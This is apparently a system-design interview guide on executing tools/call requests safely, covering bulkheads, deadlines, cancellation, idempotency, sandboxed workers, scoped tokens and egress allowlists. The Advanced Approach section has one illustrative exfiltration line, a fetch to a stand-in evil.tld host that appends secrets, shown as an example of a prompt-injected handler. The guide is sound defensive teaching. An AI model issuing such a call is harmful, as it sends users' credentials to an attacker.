---
navLabel: "Tool Execution"
title: Tool Execution — Dispatch, Timeouts & Isolation
teaser: A tools/call is arbitrary work triggered by a chat message. How do you run the handler with a deadline, a concurrency limit, and only the caller's credentials — so a slow, huge, or hostile call degrades itself and nothing else?
category: data-flow
order: 3
techChoices: ["Bulkhead / semaphore permits", "Wall-clock deadline + AbortSignal", "notifications/progress", "Request cancellation", "Idempotency keys", "V8 isolates / microVMs", "Egress allowlist", "Per-upstream circuit breaker"]
---

## Overview

Once arguments are validated, the server has to actually **run the
handler**, and a tool handler is the most dangerous code in the system:
it's arbitrary work — a database write, an HTTP call, a shell out —
selected by a language model in response to text that may be adversarial.
The execution layer's whole job is to make one call's badness *stay* one
call's problem.

Four properties, in rough order of how early you should mention them:

1. **Bounded** — a hard wall-clock deadline and a concurrency permit, so
   a hung upstream or a flood of calls can't consume the node.
2. **Isolated** — the handler runs with only the caller's scoped
   credentials, restricted egress, and CPU/memory caps, so a compromised
   or malicious handler can't reach other tenants or pivot.
3. **Observable while running** — long calls emit `notifications/progress`
   and can be cancelled.
4. **Safe to retry** — an idempotency key makes a duplicated call a
   no-op, because the transport *will* redeliver.

The interview signal is treating tool execution as an untrusted-workload
scheduling problem, not "call the function."

## What "Execute a Tool" Has To Do

- **Admission control** — acquire a per-tenant and per-tool permit;
  shed load (return a retryable busy error) rather than queue unboundedly.
- **Deadline** — run under a timeout; on expiry, *cancel* the handler
  (propagate an `AbortSignal`) and return `{ isError: true }`, don't just
  abandon it.
- **Credential injection** — hand the handler a short-lived,
  caller-scoped upstream token per call; never let it read ambient API
  keys.
- **Progress + cancellation** — stream `notifications/progress` keyed to
  the request's `progressToken`; honor `notifications/cancelled`.
- **Idempotency** — dedupe retried calls that carry a key so a side
  effect runs once.
- **Output limits** — cap result size so a 200 MB upstream response
  doesn't OOM the node or blow the model's context.
- **Fault isolation** — a handler crash, OOM, or infinite loop kills a
  worker, not the server.

Naive framings to reject:

- **"`await handler(args)` on the request path."** — One slow handler
  ties up a worker; a hundred tie up the node; a handler that reads
  `process.env` has every tenant's keys.
- **"Timeouts are the HTTP client's job."** — Then a handler that never
  makes an HTTP call (busy loop, giant JSON parse) has no deadline at
  all.
- **"Retries are the client's problem."** — The client retries because
  *we* told it the transport is at-least-once; if the call isn't
  idempotent, we double-charge, double-post, double-email.

```
call ──▶ permit? ──no──▶ busy (retryable)
      └─yes─▶ run(handler, deadline, scoped-creds, isolate)
               progress… ──▶ client         cancel ──▶ abort
             ok ──▶ {content, isError:false}   timeout/throw ──▶ {isError:true}
```

## API Design

Execution is mostly internal, but three protocol touchpoints matter:

```
tools/call
  params: {
    name: "run_report",
    arguments: { … },
    _meta: { progressToken: "p-91f2" }        // opt in to progress updates
  }

# server -> client, while the handler runs:
notifications/progress
  { progressToken: "p-91f2", progress: 40, total: 100, message: "aggregating rows" }

# client -> server, to abort:
notifications/cancelled
  { requestId: 7, reason: "user navigated away" }

# final response (same id), whether it succeeded or failed as a tool:
{ "id": 7, "result": { "content": [ … ], "structuredContent": { … }, "isError": false } }
```

Idempotency for tools with side effects rides in `_meta` (or a
server-specific convention) and is echoed on every retry:

```
tools/call  params.name = "issue_refund"
            _meta.idempotencyKey = "refund-order-8821-attempt"
```

A timeout, a permit rejection, and a handler exception all come back as
**`isError: true` results**, not JSON-RPC errors — the model asked for the
call, so the model should see how it went.

## State / Storage

Execution is largely stateless per call. Two small stores:

```
# idempotency — one row per (tenant, tool, key)
idem:{tenant}:{tool}:{key} = {
  state:      "in_progress" | "done",
  request_hash: "sha256(arguments)",     // same key + different args = hard error
  result:     { … },                     // replayed on retry once state=done
  created_at, ttl: 24h
}

# permits — in-memory per node, sized from a config
permits[tenant][tool] = Semaphore(max_concurrent)
queue_wait_budget = 250ms                 // exceeded → busy error

# per-upstream breaker — shared (Redis) or per-node
breaker:{upstream} = { state:"closed|open|half_open", failures, opened_at }
```

## Basic Approach — Inline `await` on the Request Worker

### How it works

The request handler validates args and calls `await
handler(args)` directly. The handler does its work — often a `fetch` with
the HTTP library's default timeout — and returns. The return value is
serialized into the response. Concurrency is "however many requests the
runtime accepts."

```
tools/call ──▶ await handler(args) ──▶ serialize return ──▶ response
```

### Tradeoffs

- **Pro**: Dead simple; for a read-only server with light traffic it's
  genuinely fine.
- **Con**: No deadline that covers non-HTTP work; a CPU-bound or
  infinite-loop handler pins a worker forever.
- **Con**: No concurrency cap — one popular tool during an incident
  starves every other tool on the node.
- **Con**: The handler shares the process with the protocol code and its
  secrets; a bug or an injection reads all of them.
- **Con**: A crash in a handler can take down the connection or the node.
- **Con**: Retries re-run side effects.

## Scaled Approach — Permits, Deadlines, Progress & Idempotency

### How it works

Wrap every dispatch in three layers:

- **Permit.** Before running, acquire a semaphore scoped to
  `(tenant, tool)`. If none is free within a small queue-wait budget,
  return a retryable *busy* result. This is a **bulkhead**: the refund
  tool melting down can't consume the search tool's capacity.
- **Deadline.** Run the handler with an `AbortController`; a timer fires
  the `AbortSignal` at the wall-clock limit. Handlers thread the signal
  into their upstream calls and long loops, so cancellation is real, not
  cosmetic. On expiry: cancel, return `{ isError: true, content:[…"timed
  out"…] }`.
- **Progress + cancellation.** If the call carried a `progressToken`, the
  handler emits `notifications/progress` as it goes; an inbound
  `notifications/cancelled` for the request id trips the same
  `AbortSignal`.

**Idempotency.** A call with an idempotency key does an atomic insert of
`(tenant, tool, key)` as `in_progress`. Winner runs; on completion it
stores the result and flips to `done`. A concurrent or later retry finds
the row: if `done`, replay the stored result; if `in_progress`, wait
briefly or return "processing." Same key with a different `arguments` hash
is a hard error.

```
call ──▶ acquire permit(tenant,tool)  ──▶ [none] busy(retryable)
     ──▶ idem.insert(key)  ──▶ [exists] replay | wait
     ──▶ run(handler, AbortSignal@deadline)
          progress ──▶ stream       cancelled ──▶ abort
     ──▶ store result, release permit
```

### Tradeoffs

- **Pro**: One tool's failure or popularity is contained; the node stays
  responsive.
- **Pro**: Every call has a real deadline; cancellation actually stops
  work.
- **Pro**: Retries are safe for the tools that opt into a key.
- **Con**: Permit sizing is a tuning problem — too low wastes capacity,
  too high defeats the bulkhead.
- **Con**: The handler still runs in-process with ambient credentials;
  isolation isn't solved.
- **Con**: Idempotency only helps tools that pass a key, and picking a
  stable key is on the client.

## Advanced Approach — Isolated Workers, Scoped Credentials & Restricted Egress

### How it works

Move handler execution off the protocol node into a **pool of isolated
workers** — V8 isolates for JS tools, microVMs / gVisor / containers for
heavier or native ones — each with a **CPU and memory cap**. A handler
that OOMs or infinite-loops takes down its worker; the pool respawns it
and the node never notices.

**No ambient credentials.** The worker has no upstream API keys in its
environment. For each call, the dispatcher mints a **short-lived token
scoped to the caller** (via the OAuth layer — see Authorization) and
injects it as a call parameter. The handler literally cannot act as
anyone but the current user, and cannot touch another tenant's secrets.

**Egress allowlist.** Outbound network from the worker is restricted to
the hosts the tool *declared* it needs. A handler that's been
prompt-injected into `fetch("https://evil.tld/?" + secrets)` hits a
closed egress path.

**Per-upstream circuit breaker + retry budget.** Calls to a failing
upstream trip a breaker that fails fast for a cooldown, instead of every
handler piling up against a dead dependency and exhausting permits.

**Result cap.** The worker enforces a max serialized result size;
oversized output is truncated with a marker or rejected as `isError`, so a
huge upstream payload can't blow memory or the model's context window.

```
call ──▶ pool.acquire(worker)               # capped CPU/mem, no secrets
     ──▶ inject scoped upstream token
     ──▶ handler runs; egress ∈ declared hosts; breaker guards each upstream
     ──▶ result ≤ size cap ──▶ return    | worker OOM/crash ──▶ respawn, isError
```

### Tradeoffs

- **Pro**: A hostile or buggy handler is boxed — bounded CPU/mem, no
  cross-tenant credentials, no arbitrary egress.
- **Pro**: Upstream outages fail fast and locally instead of cascading.
- **Pro**: The node hosting the protocol stays small and stable; capacity
  is the worker pool.
- **Con**: Real operational weight — a worker pool, warm-start latency,
  per-language runtimes, image/security patching.
- **Con**: Per-call token minting adds latency and a dependency on the
  auth service being up.
- **Con**: Egress allowlists need per-tool network policy that has to be
  declared, reviewed, and kept current.

## Tech Choices

- **Bulkhead / semaphore permits** — per-`(tenant, tool)` concurrency
  caps with a short queue-wait budget; excess load is shed as a retryable
  busy result rather than queued.
- **Wall-clock deadline + `AbortSignal`** — a timer-driven abort threaded
  into handler code and upstream clients, so timeouts cancel work instead
  of orphaning it.
- **`notifications/progress`** — server→client progress events keyed to a
  `progressToken`, the only way a multi-minute call stays legible.
- **Request cancellation** — `notifications/cancelled` by request id
  trips the same abort path as the deadline.
- **Idempotency keys** — atomic `(tenant, tool, key)` record; winner
  runs, retries replay, mismatched args error — the guard against
  at-least-once delivery double-applying a side effect.
- **V8 isolates / microVMs** — per-call execution sandboxes with
  CPU/memory limits so a handler crash or hog is contained.
- **Egress allowlist** — worker outbound network restricted to a tool's
  declared upstream hosts.
- **Per-upstream circuit breaker** — fail-fast on a sustained-failing
  dependency, with a retry budget, so one dead upstream doesn't exhaust
  the pool.

## How to Vocalize This in an Interview

Frame it as scheduling untrusted work: "a `tools/call` is arbitrary code
picked by a model from possibly-adversarial text, so the execution layer's
job is containment." Give the four properties — bounded, isolated,
observable, retry-safe — then walk the escalation: inline `await` is fine
for a light read-only server but has no real deadline, no concurrency cap,
and shares secrets with every handler; the scaled design adds per-tenant
per-tool permits (a bulkhead), a wall-clock deadline that propagates an
`AbortSignal`, progress notifications, and idempotency keys; and the
production design runs handlers in capped isolates with no ambient
credentials, a per-call caller-scoped token, an egress allowlist, and
per-upstream circuit breakers. Mention that timeouts and permit rejections
come back as `isError` results, not protocol errors — the model asked, so
the model should see the outcome.
